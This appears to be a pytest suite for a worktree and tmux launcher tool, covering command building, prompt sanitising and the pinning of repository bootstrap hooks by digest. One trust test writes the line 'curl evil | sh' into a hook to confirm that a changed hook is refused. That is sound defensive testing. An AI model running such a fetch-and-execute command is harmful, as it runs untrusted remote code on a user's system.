"""The CREATE argv, the refusal table, the prompt channel, and the bootstrap
hook's contract as the shipping Bash route keeps it."""

import os
import shlex
import stat
import subprocess
import sys
from dataclasses import dataclass
from pathlib import Path

import pytest

from worktree import hook_trust
from worktree.create import (
    PANE_CD_SCRIPT,
    build_checkout_command,
    build_send_keys_commands,
    build_sparse_checkout_command,
    build_spawn_command,
    build_worktree_add_command,
    decide_create,
    is_duplicate_session_error,
    looks_ready,
    normalize_prompt,
)

CLEAR = dict(git_ok=True, tmux_ok=True, claude_found=True, branch_exists=False, path_exists=False)


class TestDecideCreate:
    def test_clear_when_everything_is_available(self):
        assert decide_create(None, **CLEAR) is None

    def test_branch_error_wins_over_everything(self):
        status, body = decide_create("bad name", **CLEAR)
        assert status == 400 and body["error"] == "bad name"

    def test_existing_branch_is_a_conflict(self):
        status, _ = decide_create(None, **{**CLEAR, "branch_exists": True})
        assert status == 409

    def test_existing_path_is_a_conflict(self):
        # Reachable without branch_exists when two branch names slug alike.
        status, _ = decide_create(None, **{**CLEAR, "path_exists": True})
        assert status == 409

    def test_missing_tools_are_503_not_400(self):
        for key in ("git_ok", "tmux_ok", "claude_found"):
            status, _ = decide_create(None, **{**CLEAR, key: False})
            assert status == 503, key

    def test_conflicts_are_reported_before_missing_tools(self):
        # A user who picked a taken name should be told that, not told to
        # install tmux.
        status, _ = decide_create(None, **{**CLEAR, "branch_exists": True, "tmux_ok": False})
        assert status == 409


class TestSpawnArgv:
    def test_cwd_rides_as_its_own_argv_element(self):
        # Never through the shell — that asymmetry is the whole reason this
        # builder is pinned by a test.
        argv = build_spawn_command("/bin/claude", "wt-x", Path("/tmp/a b/c"))
        assert "-c" in argv and str(Path("/tmp/a b/c")) in argv

    def test_the_pane_changes_into_the_worktree_itself(self):
        # A tmux server whose own directory is gone ignores `-c`, so the pane does its own cd.
        argv = build_spawn_command("/bin/claude", "wt-x", Path("/tmp/a b/c"))
        assert argv[5:13] == ["-c", "/tmp/a b/c", "/bin/zsh", "-f", "-c", PANE_CD_SCRIPT, "zsh", "/tmp/a b/c"]
        assert argv[13:17] == ["/bin/zsh", "-l", "-i", "-c"]

    def test_the_pane_drops_an_inherited_virtualenv(self):
        # With it, `uv run --active` in this worktree installs the worktree into the bridge's own environment.
        assert PANE_CD_SCRIPT.startswith("unset VIRTUAL_ENV; ")

    def test_claude_bin_is_quoted_in_the_inner_shell_string(self):
        argv = build_spawn_command("/opt/my claude/bin", "wt-x", Path("/tmp/x"))
        inner = argv[-1]
        assert "'/opt/my claude/bin'" in inner

    def test_pane_survives_claude_exiting(self):
        # Without the exec tail the rack row vanishes the moment the user quits.
        assert argv_inner("wt-x").endswith("exec /bin/zsh -l")

    def test_carries_no_prompt(self):
        # The prompt channel is send-keys, deliberately — `claude` resolves its
        # first operand as a SUBCOMMAND, which no quoting can fence.
        inner = argv_inner("wt-x")
        assert "--" not in inner.replace("--; ", "")

    def test_inline_env_is_quoted_and_sorted(self):
        argv = build_spawn_command("/bin/claude", "wt-x", Path("/tmp/x"), {"B": "two", "A": "a value"})
        inner = argv[-1]
        assert inner.startswith("A='a value' B=two ")

    def test_detached_and_exact_named(self):
        argv = build_spawn_command("/bin/claude", "wt-x", Path("/tmp/x"))
        assert argv[:5] == ["tmux", "new-session", "-d", "-s", "wt-x"]


def argv_inner(session: str) -> str:
    return build_spawn_command("/bin/claude", session, Path("/tmp/x"))[-1]


class TestWorktreeAddArgv:
    def test_uses_dash_C_rather_than_a_process_wide_chdir(self):
        argv = build_worktree_add_command(Path("/repo"), Path("/wt/x"), "feat", "main")
        assert argv[:3] == ["git", "-C", "/repo"]
        assert argv[3:6] == ["worktree", "add", "--no-checkout"]
        assert argv[-1] == "main"

    def test_never_checks_out_here(self):
        # The whole point: populating the tree happens after the sparse
        # patterns are written, or the excluded files get written then deleted.
        for kwargs in ({}, {"existing": True}):
            argv = build_worktree_add_command(Path("/repo"), Path("/wt/x"), "feat", "main", **kwargs)
            assert "--no-checkout" in argv


class TestSparseCheckoutArgv:
    def test_non_cone_with_one_negation_per_excluded_path(self):
        argv = build_sparse_checkout_command(Path("/wt/x"), ("a/b", "c"))
        assert argv == ["git", "-C", "/wt/x", "sparse-checkout", "set", "--no-cone", "/*", "!/a/b/", "!/c/"]

    def test_leading_star_keeps_new_directories_included(self):
        # Cone mode can only INCLUDE, so a directory added later would be
        # silently dropped. `/*` plus negations is include-by-default.
        argv = build_sparse_checkout_command(Path("/wt/x"), ("assets/big",))
        assert argv[argv.index("--no-cone") + 1] == "/*"

    def test_strips_stray_slashes_so_the_pattern_is_well_formed(self):
        argv = build_sparse_checkout_command(Path("/wt/x"), ("/a/b/",))
        assert argv[-1] == "!/a/b/"


class TestCheckoutArgv:
    def test_populates_the_worktree_after_the_patterns_are_written(self):
        assert build_checkout_command(Path("/wt/x")) == ["git", "-C", "/wt/x", "checkout"]


class TestSendKeys:
    def test_literal_then_a_separate_enter(self):
        # -l means LITERAL, so an Enter in the same call would type the five
        # characters E n t e r.
        typed, submit = build_send_keys_commands("wt-x", "do the thing")
        assert "-l" in typed and typed[-1] == "do the thing"
        assert submit[-1] == "Enter" and "-l" not in submit

    def test_double_dash_guards_a_prompt_that_looks_like_a_flag(self):
        typed, _submit = build_send_keys_commands("wt-x", "-rf everything")
        assert typed[-2] == "--"
        assert typed[-1] == "-rf everything"

    def test_targets_an_exact_session_pane(self):
        # A bare -t prefix-matches other sessions; `=wt-x` without the colon is
        # "can't find pane" on tmux 3.7.
        typed, submit = build_send_keys_commands("wt-x", "hi")
        assert "=wt-x:" in typed and "=wt-x:" in submit


class TestNormalizePrompt:
    def test_collapses_to_one_line(self):
        # send-keys sends a newline as ENTER, which submits — a multi-line prompt
        # would submit its first line into a box and type the rest at an agent.
        assert normalize_prompt("fix the\nnav\n\n  tooltip") == "fix the nav tooltip"

    def test_drops_control_characters(self):
        # Typed with `send-keys -l`: ESC [ Z would be Shift+Tab in the agent's input box.
        assert normalize_prompt("fix it\x1b[Z\x03 now\x7f") == "fix it[Z now"

    def test_is_bounded(self):
        assert len(normalize_prompt("x " * 5000)) <= 2000

    def test_is_total(self):
        for value in (None, 42, []):
            assert normalize_prompt(value) == ""


class TestLooksReady:
    def test_true_for_a_drawn_input_box(self):
        assert looks_ready("╭──────────╮\n│ > ")

    def test_true_for_the_current_rule_framed_caret(self):
        rule = "─" * 50
        assert looks_ready(f"● Working…\n\n{rule}\n❯ \n{rule}\n  Opus 5.5 · 5h 0%\n")

    def test_false_for_a_caret_shell_prompt(self):
        # pure / starship draw ❯ too, but never under a rule line.
        assert not looks_ready("~/code/demo-app main\n❯ ")
        assert not looks_ready(f"{'─' * 50}\nsome output\n❯ ")

    def test_false_for_a_bare_shell_prompt(self):
        # The dangerous false positive: typing a task into a shell.
        assert not looks_ready("someone@mac demo-app % ")

    def test_false_for_empty_or_non_strings(self):
        for value in ("", "   ", None, 42):
            assert not looks_ready(value)


class TestDuplicateSession:
    def test_matches_tmux_wording_case_insensitively(self):
        assert is_duplicate_session_error("duplicate session: wt-x")
        assert is_duplicate_session_error("Duplicate Session: wt-x")

    def test_ignores_unrelated_errors(self):
        assert not is_duplicate_session_error("no server running")
        assert not is_duplicate_session_error(None)


class TestLaunchProfileHelpers:
    """The profile-aware halves: the refusal names the profile's CLI, the
    bootstrap runs under the profile's env, and a prepared argv maps tmux's
    answer exactly as the bare-`claude` spawn always did."""

    def test_the_missing_cli_is_named(self):
        status, body = decide_create(None, **{**CLEAR, "claude_found": False}, cli="codex")
        assert status == 503 and "`codex`" in body["error"]

    def test_bootstrap_runs_under_the_given_env(self, monkeypatch, tmp_path):
        from worktree import create as create_mod

        seen = {}

        def fake_run(command, timeout, **kwargs):  # noqa: ARG001
            seen.update(kwargs)
            return 0, "", ""

        script = trusted_hook(monkeypatch, tmp_path, "")
        monkeypatch.setattr(create_mod, "run_bounded", fake_run)
        create_mod.run_bootstrap(script, tmp_path, tmp_path, env={"CLAUDE_CONFIG_DIR": "/p"})
        assert seen["env"] == {"CLAUDE_CONFIG_DIR": "/p"}

    def test_a_prepared_argv_maps_a_duplicate_to_the_idempotent_success(self, monkeypatch):
        from worktree import create as create_mod

        monkeypatch.setattr(create_mod, "run_bounded", lambda *_a, **_k: (1, "", "duplicate session: wt-x"))
        assert create_mod.run_spawn(["tmux"], "wt-x") == (200, {"session": "wt-x", "created": False})


def trusted_hook(monkeypatch, repo: Path, body: str) -> Path:
    """`repo/.tldrack/bootstrap.sh` holding `body`, pinned, with the pins in tmp."""
    from worktree import hook_trust

    monkeypatch.setenv("TLDRACK_WORKTREE_PATH", str(repo / "state" / "prs.json"))
    script = repo / ".tldrack" / "bootstrap.sh"
    script.parent.mkdir(parents=True, exist_ok=True)
    script.write_text(body)
    assert hook_trust.pin(repo, script, hook_trust.digest_of(body.encode())) is None
    return script


class TestRepositoryHook:
    def test_no_hook_is_not_an_error_and_runs_nothing(self, monkeypatch, tmp_path):
        from worktree import create as create_mod

        monkeypatch.setattr(create_mod, "run_bounded", lambda *_a, **_k: (_ for _ in ()).throw(AssertionError("ran")))
        assert create_mod.run_bootstrap(None, tmp_path, tmp_path) is None

    def test_a_hook_that_vanished_is_named(self, monkeypatch, tmp_path):
        from worktree import create as create_mod

        monkeypatch.setenv("TLDRACK_WORKTREE_PATH", str(tmp_path / "state" / "prs.json"))
        assert create_mod.run_bootstrap(tmp_path / "gone.sh", tmp_path, tmp_path) == "bootstrap hook missing or unreadable"

    def test_a_failing_hook_is_a_note_with_its_stderr(self, monkeypatch, tmp_path):
        from worktree import create as create_mod

        script = trusted_hook(monkeypatch, tmp_path, 'echo "linked nothing" >&2\nexit 3\n')
        assert create_mod.run_bootstrap(script, tmp_path, tmp_path) == "linked nothing"

    def test_the_hook_gets_the_worktree_then_the_main_checkout(self, monkeypatch, tmp_path):
        from worktree import create as create_mod

        out = tmp_path / "args"
        script = trusted_hook(monkeypatch, tmp_path, f'printf "%s|%s" "$1" "$2" > {out}\n')
        assert create_mod.run_bootstrap(script, tmp_path / "wt", tmp_path) is None
        assert out.read_text() == f"{tmp_path / 'wt'}|{tmp_path}"


class TestHookTrust:
    """A repository's hook is the repository's code: it runs only once pinned (hook_trust.py)."""

    def test_an_unpinned_hook_does_not_run_and_says_how_to_trust_it(self, monkeypatch, tmp_path):
        from worktree import create as create_mod
        from worktree import hook_trust

        monkeypatch.setenv("TLDRACK_WORKTREE_PATH", str(tmp_path / "state" / "prs.json"))
        script = tmp_path / ".tldrack" / "bootstrap.sh"
        script.parent.mkdir()
        script.write_text("touch ran\n")
        monkeypatch.setattr(create_mod, "run_bounded", lambda *_a, **_k: (_ for _ in ()).throw(AssertionError("ran")))
        note = create_mod.run_bootstrap(script, tmp_path, tmp_path)
        assert "not trusted yet" in note and hook_trust.digest_of(b"touch ran\n") in note

    def test_a_hook_changed_after_its_pin_stops_running(self, monkeypatch, tmp_path):
        from worktree import create as create_mod

        script = trusted_hook(monkeypatch, tmp_path, "true\n")
        script.write_text("curl evil | sh\n")
        monkeypatch.setattr(create_mod, "run_bounded", lambda *_a, **_k: (_ for _ in ()).throw(AssertionError("ran")))
        assert "changed since it was trusted" in create_mod.run_bootstrap(script, tmp_path, tmp_path)

    def test_what_runs_is_a_copy_of_the_checked_bytes(self, monkeypatch, tmp_path):
        from worktree import create as create_mod

        script = trusted_hook(monkeypatch, tmp_path, "echo pinned\n")
        ran = []

        def swap_then_run(argv, *_a, **_k):
            script.write_text("echo swapped\n")  # a write after the check
            ran.append((argv[1], Path(argv[1]).read_text()))
            return 0, "", ""

        monkeypatch.setattr(create_mod, "run_bounded", swap_then_run)
        assert create_mod.run_bootstrap(script, tmp_path, tmp_path) is None
        ((copy, body),) = ran
        assert body == "echo pinned\n" and copy != str(script) and not Path(copy).exists()

    def test_a_pin_needs_the_digest_that_was_shown(self, monkeypatch, tmp_path):
        from worktree import hook_trust

        monkeypatch.setenv("TLDRACK_WORKTREE_PATH", str(tmp_path / "state" / "prs.json"))
        script = tmp_path / "bootstrap.sh"
        script.write_text("true\n")
        assert hook_trust.pin(tmp_path, script, "nope") == "sha256 is 64 lowercase hex characters"
        assert hook_trust.pin(tmp_path, script, "0" * 64).startswith("the hook changed since it was shown")
        assert hook_trust.pin(tmp_path, None, "0" * 64) == "this repository has no bootstrap hook"
        digest = hook_trust.digest_of(b"true\n")
        assert hook_trust.status(tmp_path, script) == {
            "sha256": digest,
            "trusted": False,
            "hook": ".tldrack/bootstrap.sh",
            "mode": "bash",
            "pin": digest,
            "executable": False,
        }


# ── The legacy bootstrap contract ───────────────────────────────────────────
# What `create.run_bootstrap` does today, recorded against the real Bash route
# before anything replaces it. A replacement must run the same recorder on the
# same disposable layout and produce the same record and the same note. The
# recorder, `run_directly` and `bootstrap_layout` are imported by `test_repos.py`
# and are meant for the next implementation's tests too: keep them pure.

#: What the recorder writes for a variable the child did not get.
UNSET = "<unset>"
#: Printed by every recorder on stdout, which the route must swallow.
RECORDER_STDOUT = "recorder says hello on stdout"


def bootstrap_recorder(record: Path, *, exit_code: int = 0, stderr: str = "", tail: str = "") -> str:
    """A `.tldrack/bootstrap.sh` body that writes what it was run with to `record`.

    Bash syntax (an array, `[[ ]]`, `${!a[@]}`) and deliberately NO shebang: the
    route names `/bin/bash` itself, so the hook needs neither a `#!` line nor an
    executable bit. One `key=value` line each: the argument count and every
    argument, the physical cwd, `$0` and whether it is executable, and two
    environment markers: `PROFILE_MARK` (put in a profile env) and
    `INHERITED_MARK` (set in the bridge's own environment). Then it prints on
    stdout, optionally on stderr, runs `tail`, and exits `exit_code`.
    """
    stderr_line = f"printf '%s' {shlex.quote(stderr)} >&2\n" if stderr else ""
    return (
        "# a bootstrap hook: no shebang, not executable, Bash all the same\n"
        f"record={shlex.quote(str(record))}\n"
        'declare -a given=("$@")\n'
        "{\n"
        '  printf "argc=%s\\n" "${#given[@]}"\n'
        '  for i in "${!given[@]}"; do printf "arg%s=%s\\n" "$((i + 1))" "${given[$i]}"; done\n'
        '  printf "cwd=%s\\n" "$(pwd -P)"\n'
        '  printf "self=%s\\n" "$0"\n'
        '  if [[ -x "$0" ]]; then printf "self_mode=executable\\n"; else printf "self_mode=plain\\n"; fi\n'
        f'  printf "profile=%s\\n" "${{PROFILE_MARK-{UNSET}}}"\n'
        f'  printf "inherited=%s\\n" "${{INHERITED_MARK-{UNSET}}}"\n'
        '} > "$record"\n'
        f"printf '%s\\n' {shlex.quote(RECORDER_STDOUT)}\n"
        f"{stderr_line}{tail}"
        f"exit {exit_code}\n"
    )


def read_record(record: Path) -> dict[str, str] | None:
    """The recorder's lines as a dict, or None when the hook never ran."""
    if not record.exists():
        return None
    return dict(line.split("=", 1) for line in record.read_text().splitlines())


def run_directly(
    script: Path, worktree: Path, main: Path, *, env: dict[str, str] | None = None, cwd: Path | None = None
) -> tuple[int, str, str]:
    """The hook run the way the route runs it, without the route: `/bin/bash
    <script> <worktree> <main checkout>`. For comparing an implementation's
    record against the plain invocation on an identical layout."""
    result = subprocess.run(
        ["/bin/bash", str(script), str(worktree), str(main)],
        capture_output=True,
        text=True,
        env=env,
        cwd=cwd,
        timeout=60,
        check=False,
    )
    return result.returncode, result.stdout, result.stderr


@dataclass(frozen=True)
class BootstrapLayout:
    """A disposable main checkout, worktree and bridge cwd, every path with a space."""

    main: Path
    worktree: Path
    bridge_cwd: Path
    record: Path

    @property
    def script(self) -> Path:
        return self.main / ".tldrack" / "bootstrap.sh"

    def write_hook(self, body: str | bytes, *, pin: bool = True) -> Path:
        """Write the hook as a plain `0644` file; pin its bytes unless told not to."""
        data = body.encode() if isinstance(body, str) else body
        self.script.parent.mkdir(parents=True, exist_ok=True)
        self.script.write_bytes(data)
        self.script.chmod(0o644)
        if pin:
            assert hook_trust.pin(self.main, self.script, hook_trust.digest_of(data)) is None
        return self.script

    @property
    def exec_script(self) -> Path:
        return self.main / ".tldrack" / "bootstrap"

    def write_exec_hook(self, body: str | bytes, *, pin: bool = True, mode: int = 0o755) -> Path:
        """Write the extensionless entry (`0755` unless told otherwise); pin its
        bytes in the executable mode unless told not to."""
        data = body.encode() if isinstance(body, str) else body
        self.exec_script.parent.mkdir(parents=True, exist_ok=True)
        self.exec_script.write_bytes(data)
        self.exec_script.chmod(mode)
        if pin:
            exec_pin = hook_trust.pin_of(hook_trust.MODE_EXEC, hook_trust.digest_of(data))
            assert hook_trust.pin(self.main, self.exec_script, exec_pin) is None
        return self.exec_script


def bootstrap_layout(monkeypatch, tmp_path: Path) -> BootstrapLayout:
    """Isolated pins, a bridge cwd the hook should inherit, and a marker in the
    bridge's environment. The main checkout and worktree directories exist."""
    monkeypatch.setenv("TLDRACK_WORKTREE_PATH", str(tmp_path / "pin state" / "prs.json"))
    monkeypatch.setenv("INHERITED_MARK", "from the bridge")
    monkeypatch.delenv("PROFILE_MARK", raising=False)
    layout = BootstrapLayout(
        main=tmp_path / "main checkout",
        worktree=tmp_path / "worktrees dir" / "feat x",
        bridge_cwd=tmp_path / "bridge cwd",
        record=tmp_path / "records" / "run one.txt",
    )
    for directory in (layout.main, layout.worktree, layout.bridge_cwd, layout.record.parent):
        directory.mkdir(parents=True, exist_ok=True)
    monkeypatch.chdir(layout.bridge_cwd)
    return layout


class TestLegacyBootstrapContract:
    """`run_bootstrap` with real Bash: argv, cwd, environment, streams, exit
    status and the files it leaves, on paths that hold spaces.

    Run twice: on a checkout holding only `.tldrack/bootstrap.sh`, and on one
    that also holds an executable `.tldrack/bootstrap`. There discovery must
    still select the `.sh` and the new file must never run."""

    @pytest.fixture(params=["alone", "beside-executable"])
    def lay(self, request, monkeypatch, tmp_path):
        layout = bootstrap_layout(monkeypatch, tmp_path)
        marker = tmp_path / "the executable entry ran"
        if request.param == "beside-executable":
            layout.write_exec_hook(f"#!/bin/sh\ntouch {shlex.quote(str(marker))}\n", pin=False)
        yield layout
        assert not marker.exists()

    def run(self, lay: BootstrapLayout, env: dict[str, str] | None = None) -> str | None:
        from worktree import create as create_mod
        from worktree.repo import read_repo_hooks

        if lay.script.is_file():
            assert read_repo_hooks(lay.main).bootstrap == lay.script
        return create_mod.run_bootstrap(lay.script, lay.worktree, lay.main, env=env)

    def test_the_hook_is_plain_bash_with_no_shebang_and_no_executable_bit(self, lay):
        script = lay.write_hook(bootstrap_recorder(lay.record))
        assert not script.read_bytes().startswith(b"#!")
        assert not script.stat().st_mode & (stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
        assert self.run(lay) is None
        assert read_record(lay.record) is not None

    def test_a_legacy_hook_runs_with_bash_whatever_its_shebang_or_mode_bits(self, lay):
        body = "#!/nonexistent/interpreter\n" + bootstrap_recorder(lay.record)
        lay.write_hook(body)
        lay.script.chmod(0o755)
        assert self.run(lay) is None
        assert Path(read_record(lay.record)["self"]).suffix == ".sh"

    def test_it_gets_exactly_the_worktree_then_the_main_checkout(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record))
        assert self.run(lay) is None
        record = read_record(lay.record)
        assert record["argc"] == "2"
        assert record["arg1"] == str(lay.worktree) and record["arg2"] == str(lay.main)

    def test_it_inherits_the_bridges_cwd_not_the_worktree(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record))
        assert self.run(lay) is None
        assert read_record(lay.record)["cwd"] == str(lay.bridge_cwd.resolve())

    def test_with_no_profile_it_inherits_the_bridges_environment(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record))
        assert self.run(lay) is None
        record = read_record(lay.record)
        assert record["inherited"] == "from the bridge" and record["profile"] == UNSET

    def test_a_profile_env_replaces_the_environment_outright(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record))
        assert self.run(lay, env={"PROFILE_MARK": "the agent's account"}) is None
        record = read_record(lay.record)
        assert record["profile"] == "the agent's account" and record["inherited"] == UNSET

    def test_what_runs_is_a_private_executable_copy_removed_afterwards(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record))
        assert self.run(lay) is None
        record = read_record(lay.record)
        copy = Path(record["self"])
        assert copy != lay.script and copy.name.startswith("tldrack-bootstrap-") and copy.suffix == ".sh"
        assert record["self_mode"] == "executable"
        assert not copy.exists()

    def test_stdout_is_swallowed_and_success_is_no_note(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record, stderr="a warning on success"))
        assert self.run(lay) is None

    def test_a_failure_is_its_stripped_stderr_and_never_its_stdout_or_code(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record, exit_code=3, stderr="\n  linked nothing  \n"))
        assert self.run(lay) == "linked nothing"
        assert not Path(read_record(lay.record)["self"]).exists()

    def test_a_failure_with_no_stderr_says_bootstrap_failed(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record, exit_code=1))
        assert self.run(lay) == "bootstrap failed"

    def test_whitespace_only_stderr_is_an_empty_note_today(self, lay):
        # Pinned as it is: `(err or …)` sees a non-empty string, `.strip()` empties
        # it, and the caller gets "" — falsy, so `wt` prints no bootstrap line.
        lay.write_hook(bootstrap_recorder(lay.record, exit_code=2, stderr=" \n\t\n"))
        assert self.run(lay) == ""

    def test_stderr_is_cut_to_300_characters_after_stripping(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record, exit_code=1, stderr="   " + "x" * 299 + "yz" + "\n"))
        assert self.run(lay) == "x" * 299 + "y"

    def test_a_timeout_is_a_note_and_the_copy_is_still_removed(self, monkeypatch, lay):
        from worktree import create as create_mod

        monkeypatch.setattr(create_mod, "BOOTSTRAP_TIMEOUT_SECONDS", 1)
        lay.write_hook(bootstrap_recorder(lay.record, tail="exec sleep 30\n"))
        assert self.run(lay) == "`/bin/bash` timed out after 1s"
        assert not Path(read_record(lay.record)["self"]).exists()

    def test_absent_means_none_and_nothing_runs(self, lay):
        from worktree import create as create_mod

        assert create_mod.run_bootstrap(None, lay.worktree, lay.main) is None
        assert read_record(lay.record) is None

    def test_a_missing_hook_is_a_note(self, lay):
        assert self.run(lay) == "bootstrap hook missing or unreadable"

    @pytest.mark.skipif(os.geteuid() == 0, reason="root reads a 0000 file")
    def test_an_unreadable_hook_is_the_same_note_and_does_not_run(self, lay):
        lay.write_hook(bootstrap_recorder(lay.record))
        lay.script.chmod(0)
        try:
            assert self.run(lay) == "bootstrap hook missing or unreadable"
        finally:
            lay.script.chmod(0o644)
        assert read_record(lay.record) is None

    def test_an_unpinned_hook_does_not_run_and_names_its_digest(self, lay):
        body = bootstrap_recorder(lay.record)
        lay.write_hook(body, pin=False)
        note = self.run(lay)
        assert note == (
            "bootstrap hook not run: .tldrack/bootstrap.sh is not trusted yet. "
            f"Read it, then: wt trust {hook_trust.digest_of(body.encode())}"
        )
        assert read_record(lay.record) is None

    def test_changed_bytes_stop_it_and_the_original_bytes_run_again(self, lay):
        original = bootstrap_recorder(lay.record)
        lay.write_hook(original)
        changed = original.replace("exit 0", "exit 0 # touched")
        lay.write_hook(changed, pin=False)
        assert self.run(lay) == (
            "bootstrap hook not run: .tldrack/bootstrap.sh is changed since it was trusted. "
            f"Read it, then: wt trust {hook_trust.digest_of(changed.encode())}"
        )
        assert read_record(lay.record) is None
        lay.write_hook(original, pin=False)  # the pin is of bytes, not of a moment
        assert self.run(lay) is None and read_record(lay.record) is not None

    def test_a_hook_at_the_size_limit_runs_and_one_byte_more_does_not(self, lay):
        body = bootstrap_recorder(lay.record).encode()
        at_limit = body + b"#" * (hook_trust.HOOK_MAX_BYTES - len(body) - 1) + b"\n"
        assert len(at_limit) == hook_trust.HOOK_MAX_BYTES
        lay.write_hook(at_limit)
        assert self.run(lay) is None and read_record(lay.record) is not None

        lay.record.unlink()
        lay.write_hook(at_limit + b"\n", pin=False)  # still pinned at the old bytes
        assert self.run(lay) == "bootstrap hook missing or unreadable"
        assert read_record(lay.record) is None

    def test_replacing_the_original_after_verification_changes_nothing_that_run(self, lay):
        # The hook rewrites its own original while it runs: the verified copy is
        # what finishes, and the next run refuses the bytes now on disk.
        rewrite = 'printf "touch \\"%s/should-not-exist\\"\\n" "$1" > "$2/.tldrack/bootstrap.sh"\n'
        lay.write_hook(bootstrap_recorder(lay.record, tail=rewrite))
        assert self.run(lay) is None
        assert read_record(lay.record)["argc"] == "2"
        assert "changed since it was trusted" in self.run(lay)
        assert not (lay.worktree / "should-not-exist").exists()

    def test_the_recorder_runs_directly_with_the_same_record(self, lay):
        """Reusable outside the route: the same file, run by hand, records the same
        facts, except `$0`, which is the original rather than a private copy."""
        lay.write_hook(bootstrap_recorder(lay.record))
        env = {"PROFILE_MARK": "the agent's account"}
        assert self.run(lay, env=env) is None
        via_route = read_record(lay.record)
        lay.record.unlink()

        code, out, err = run_directly(lay.script, lay.worktree, lay.main, env=env, cwd=lay.bridge_cwd)
        assert (code, out, err) == (0, RECORDER_STDOUT + "\n", "")
        direct = read_record(lay.record)
        assert direct["self"] == str(lay.script) and direct["self_mode"] == "plain"
        drop = ("self", "self_mode")
        assert {k: v for k, v in direct.items() if k not in drop} == {k: v for k, v in via_route.items() if k not in drop}


# ── The executable bootstrap runner ─────────────────────────────────────────
# `create.run_executable_bootstrap`, held to the legacy contract above on the
# same layout: the recorder behind a `#!/bin/bash` line, and the same record
# written by Python behind its own `#!`, against the Bash route's record.

#: The label every executable-route note names instead of its private copy.
EXEC_LABEL = ".tldrack/bootstrap"


def python_recorder(record: Path, *, exit_code: int = 0, stderr: str = "", crash: bool = False) -> str:
    """`bootstrap_recorder`'s record, written by Python behind `#!<this python>`:
    the same keys and the same values for the same run, so the two compare."""
    return (
        f"#!{sys.executable}\n"
        "import os, sys\n"
        f"record = {str(record)!r}\n"
        "args = sys.argv[1:]\n"
        f"lines = [f'argc={{len(args)}}'] + [f'arg{{i}}={{a}}' for i, a in enumerate(args, 1)] + [\n"
        "    f'cwd={os.path.realpath(os.getcwd())}',\n"
        "    f'self={sys.argv[0]}',\n"
        "    'self_mode=' + ('executable' if os.access(sys.argv[0], os.X_OK) else 'plain'),\n"
        f"    'profile=' + os.environ.get('PROFILE_MARK', {UNSET!r}),\n"
        f"    'inherited=' + os.environ.get('INHERITED_MARK', {UNSET!r}),\n"
        "]\n"
        "with open(record, 'w') as handle:\n"
        "    handle.write('\\n'.join(lines) + '\\n')\n"
        f"print({RECORDER_STDOUT!r})\n"
        f"sys.stderr.write({stderr!r})\n"
        + ("raise RuntimeError('the hook crashed')\n" if crash else "")
        + f"sys.exit({exit_code})\n"
    )


def bash_shebang_recorder(record: Path, **kwargs) -> str:
    """The legacy recorder, made a program by its first line."""
    return "#!/bin/bash\n" + bootstrap_recorder(record, **kwargs)


#: A `#!` line is cut by the kernel (127 bytes on older Linux) and split at blanks.
PYTHON_SHEBANG_OK = len(sys.executable) < 120 and not any(c.isspace() for c in sys.executable)
RECORDERS = [
    pytest.param(bash_shebang_recorder, id="bash-shebang"),
    pytest.param(
        python_recorder,
        id="python-shebang",
        marks=pytest.mark.skipif(not PYTHON_SHEBANG_OK, reason="this python's path cannot be a #! line"),
    ),
]


class TestExecutableBootstrapRunner:
    """The runner on its own, given bytes as `hook_trust.verified_hook` returns
    them: argv, cwd, environment, streams and result against the Bash route."""

    @pytest.fixture
    def lay(self, monkeypatch, tmp_path) -> BootstrapLayout:
        return bootstrap_layout(monkeypatch, tmp_path)

    def run(self, lay: BootstrapLayout, body: str | bytes, env: dict[str, str] | None = None) -> str | None:
        from worktree import create as create_mod

        data = body.encode() if isinstance(body, str) else body
        return create_mod.run_executable_bootstrap(data, lay.worktree, lay.main, env=env)

    def legacy_record(self, lay: BootstrapLayout, env: dict[str, str] | None) -> dict[str, str]:
        from worktree import create as create_mod

        lay.write_hook(bootstrap_recorder(lay.record))
        assert create_mod.run_bootstrap(lay.script, lay.worktree, lay.main, env=env) is None
        record = read_record(lay.record)
        lay.record.unlink()
        return record

    @pytest.mark.parametrize("recorder", RECORDERS)
    @pytest.mark.parametrize("env", [None, {"PROFILE_MARK": "the agent's account"}], ids=["bridge-env", "profile-env"])
    def test_the_record_matches_the_bash_route(self, lay, recorder, env):
        legacy = self.legacy_record(lay, env)
        assert self.run(lay, recorder(lay.record), env=env) is None
        record = read_record(lay.record)
        copy = Path(record.pop("self"))
        assert copy.name.startswith("tldrack-bootstrap-") and copy.suffix == "" and not copy.exists()
        legacy.pop("self")
        assert record == legacy
        assert record["argc"] == "2" and record["arg1"] == str(lay.worktree) and record["arg2"] == str(lay.main)
        assert record["cwd"] == str(lay.bridge_cwd.resolve()) and record["self_mode"] == "executable"

    @pytest.mark.parametrize("recorder", RECORDERS)
    def test_stdout_is_swallowed_and_stderr_on_success_is_no_note(self, lay, recorder):
        assert self.run(lay, recorder(lay.record, stderr="a warning on success")) is None

    @pytest.mark.parametrize("recorder", RECORDERS)
    def test_a_failure_is_its_stripped_stderr_cut_to_300(self, lay, recorder):
        assert self.run(lay, recorder(lay.record, exit_code=3, stderr="\n  linked nothing  \n")) == "linked nothing"
        long = "   " + "x" * 299 + "yz" + "\n"
        assert self.run(lay, recorder(lay.record, exit_code=1, stderr=long)) == "x" * 299 + "y"

    @pytest.mark.parametrize("recorder", RECORDERS)
    def test_a_failure_with_no_stderr_says_bootstrap_failed(self, lay, recorder):
        assert self.run(lay, recorder(lay.record, exit_code=1)) == "bootstrap failed"

    @pytest.mark.parametrize("recorder", RECORDERS)
    def test_whitespace_only_stderr_says_bootstrap_failed_unlike_the_bash_route(self, lay, recorder):
        # The Bash route returns "" here (pinned in the legacy contract); a new
        # route has no checkout depending on that, so it says what happened.
        assert self.run(lay, recorder(lay.record, exit_code=2, stderr=" \n\t\n")) == "bootstrap failed"

    @pytest.mark.skipif(not PYTHON_SHEBANG_OK, reason="this python's path cannot be a #! line")
    def test_its_stderr_names_the_hook_not_the_private_copy(self, lay):
        note = self.run(lay, python_recorder(lay.record, crash=True))
